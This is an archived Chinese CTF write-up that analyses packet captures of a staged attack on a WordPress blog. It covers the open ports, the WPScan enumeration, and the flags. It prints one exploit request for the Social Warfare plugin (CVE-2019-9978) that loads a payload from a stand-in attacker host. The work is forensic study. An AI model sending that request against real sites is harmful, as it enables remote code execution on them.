---
title: KinghtCTF2026
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/01/22/kinghtctf2026
published_at: '2026-01-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: KingCTF2026 流量分析1 场景：一家名为“Knight Blog”的中…
license: 版权归原作者所有
content_hash: sha256:d216db873ea944fb0cafa28beaaf973707523966bc94a9f81c33dc8be7bf7490
---

> **原文标题**：KinghtCTF2026
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/01/22/kinghtctf2026>
> **发布日期**：2026-01-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2026年1月22日2026年1月22日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# KingCTF2026

## 流量分析1

```bash
场景：一家名为“Knight Blog”的中型在线学习公司最近在其基础设施上检测到可疑的网络活动。作为Knight安全响应团队的首席取证分析师，您被召集来调查此事。IT团队向您提供了三个数据包捕获文件，这些文件分别记录了疑似协同网络攻击的不同阶段。您的任务是分析这些捕获文件，追踪攻击者的行动轨迹，并揭露此次攻击的全部范围。

问题：我们的入侵检测系统(IDS)在第一个捕获文件中标记出一些可疑的扫描活动。攻击者正在探测我们的网络，以识别潜在的入口点。请分析流量，并确定目标系统上有多少个端口处于开放状态。
```

![image-20260121001151048](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121001151048.png)

第一个端口很明显是http的80端口，从图片当中的TCP的info即可看出，80端口一直在服务，当然因为**80端口**是默认的HTTP端口，用于非加密的HTTP通信，通过TCP协议来传输。

流量当中出现了ARP协议，是地址解析协议，通过解析[网络层地址](https://baike.baidu.com/item/%E7%BD%91%E7%BB%9C%E5%B1%82%E5%9C%B0%E5%9D%80/690961?fromModule=lemma_inlink)来找寻[数据链路层](https://baike.baidu.com/item/%E6%95%B0%E6%8D%AE%E9%93%BE%E8%B7%AF%E5%B1%82/4329290?fromModule=lemma_inlink)地址的[网络传输协议](https://baike.baidu.com/item/%E7%BD%91%E7%BB%9C%E4%BC%A0%E8%BE%93%E5%8D%8F%E8%AE%AE/332131?fromModule=lemma_inlink)，不占用端口

![image-20260121000636673](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121000636673.png)

`RST`表示端口关闭

出现了NTP协议，用来同步时间，网络时间协议（Network Time Protocol，NTP）

**QUIC**协议是**快速UDP网络连接**，传输数据

![image-20260121001437005](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121001437005.png)

443也在响应？刚开始我也是想的3个端口，但是443端口的流量从192.168.1.103指向150.171.27.12，150.171.27.12这个地址是微软的公网 IP，所以不算

![image-20260121001845655](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121001845655.png)

看到了22端口

```bash
在初始侦察阶段，攻击者收集了有关网络基础设施的信息。我们需要确定此次捕获中充当默认网关的网络设备的供应商。此信息有助于我们了解是否存在任何特定供应商的漏洞被利用。
```

![image-20260121082850539](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121082850539.png)

流量当中出现了ARP协议，是地址解析协议，通过解析[网络层地址](https://baike.baidu.com/item/%E7%BD%91%E7%BB%9C%E5%B1%82%E5%9C%B0%E5%9D%80/690961?fromModule=lemma_inlink)来找寻[数据链路层](https://baike.baidu.com/item/%E6%95%B0%E6%8D%AE%E9%93%BE%E8%B7%AF%E5%B1%82/4329290?fromModule=lemma_inlink)地址的[网络传输协议](https://baike.baidu.com/item/%E7%BD%91%E7%BB%9C%E4%BC%A0%E8%BE%93%E5%8D%8F%E8%AE%AE/332131?fromModule=lemma_inlink)，不占用端口

在一堆APR协议中出现了传输信息的TCP协议，说明请求成功。

## 流量分析2

```bash
攻击者似乎已识别出我们服务器上运行的某个 Web 应用程序。我们需要确定攻击者的目标是哪个应用程序。请在捕获的文件中找到与该应用程序关联的版本号和用户名。

下载：pcap2.pcapng

Flag 格式：KCTF{版本_用户名}
```

6.9

kadmin_user

KCTF{6.9_kadmin_user}

![image-20260121092555887](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/KinghtCTF2026/image-20260121092555887.png)

```bash
GET /wordpress/index.php/feed/atom/ HTTP/1.1
Host: 192.168.1.102
Accept: */*
Accept-Encoding: gzip, deflate
Cookie: wordpress_test_cookie=WP%20Cookie%20check
User-Agent: WPScan v3.8.28 (https://wpscan.com/wordpress-security-scanner)
Referer: http://192.168.1.102/wordpress/

HTTP/1.1 200 OK
Date: Mon, 19 Jan 2026 16:40:34 GMT
Server: Apache/2.4.58 (Ubuntu)
Last-Modified: Sun, 18 Jan 2026 19:22:12 GMT
ETag: "bc21884ef1676e1e503cce8f71586ddf"
Link: <http://192.168.1.102/wordpress/index.php/wp-json/>; rel="https://api.w.org/"
Content-Length: 1797
Content-Type: application/atom+xml; charset=UTF-8

<?xml version="1.0" encoding="UTF-8"?><feed
    xmlns="http://www.w3.org/2005/Atom"
    xmlns:thr="http://purl.org/syndication/thread/1.0"
    xml:lang="en-US"
    >
    <title type="text">KnightBlog Returns</title>
    <subtitle type="text"></subtitle>

    <updated>2026-01-18T19:22:12Z</updated>

    <link rel="alternate" type="text/html" href="http://192.168.1.102/wordpress" />
    <id>http://192.168.1.102/wordpress/index.php/feed/atom/</id>
    <link rel="self" type="application/atom+xml" href="http://192.168.1.102/wordpress/index.php/feed/atom/" />

    <generator uri="https://wordpress.org/" version="6.9">WordPress</generator>
    <entry>
        <author>
            <name>kadmin_user</name>
                            <uri>http://192.168.1.102/wordpress</uri>
                        </author>

        <title type="html"><![CDATA[Hello world!]]></title>
        <link rel="alternate" type="text/html" href="http://192.168.1.102/wordpress/index.php/2026/01/18/hello-world/" />

        <id>http://192.168.1.102/wordpress/?p=1</id>
        <updated>2026-01-18T19:22:12Z</updated>
        <published>2026-01-18T19:22:12Z</published>
        <category scheme="http://192.168.1.102/wordpress" term="Uncategorized" />
        <summary type="html"><![CDATA[Welcome to WordPress. This is your first post. Edit or delete it, then start writing!]]></summary>

                    <content type="html" xml:base="http://192.168.1.102/wordpress/index.php/2026/01/18/hello-world/"><![CDATA[
<p>Welcome to WordPress. This is your first post. Edit or delete it, then start writing!</p>
]]></content>

                    <link rel="replies" type="text/html" href="http://192.168.1.102/wordpress/index.php/2026/01/18/hello-world/#comments" thr:count="1" />
            <link rel="replies" type="application/atom+xml" href="http://192.168.1.102/wordpress/index.php/2026/01/18/hello-world/feed/atom/" thr:count="1" />
            <thr:total>1</thr:total>
            </entry>
    </feed>

GET /wordpress/feed/rdf/ HTTP/1.1
Host: 192.168.1.102
Accept: */*
Accept-Encoding: gzip, deflate
Cookie: wordpress_test_cookie=WP%20Cookie%20check
User-Agent: WPScan v3.8.28 (https://wpscan.com/wordpress-security-scanner)
Referer: http://192.168.1.102/wordpress/
```

在http附件里面翻找数据很大的，也看到了类似于admin的名字

```bash
我们的 Web 应用程序因一个存在漏洞的插件而遭到入侵。攻击者利用已知漏洞获得了初始访问权限。请找出被利用的漏洞插件及其版本。

使用 pcap2.pcapng 解决此问题。
```

攻击者通过请求插件的调试接口触发漏洞，例如：

```
/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://<攻击者主机>/payload.txt
```

该请求利用了 Social Warfare 插件的 `swp_debug` 调试参数加载远程恶意Payload，从而在目标服务器上执行代码。上述路径正是抓包中攻击者访问的 `/wp-content/plugins/social-warfare/` 插件目录后，进一步利用漏洞的关键请求。通过该漏洞，攻击者成功对目标 WordPress 应用实施了远程代码执行攻击。

**插件名称**：Social Warfare

**插件版本**：3.5.2（推测基于抓包中插件 readme 文件内容，Social Warfare 插件 3.5.3 之前的版本均存在该漏洞

CVE-2019-9978

KCTF{social_warfare_3.5.2}

[KinghtCTF2026](https://grrchmy.cn/2026/01/22/kinghtctf2026/)
<https://grrchmy.cn/2026/01/22/kinghtctf2026/>

作者
:   清屿

发布于
:   2026年1月22日

更新于
:   2026年1月22日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#KingHTCTF](https://grrchmy.cn/tag/kinghtctf/)
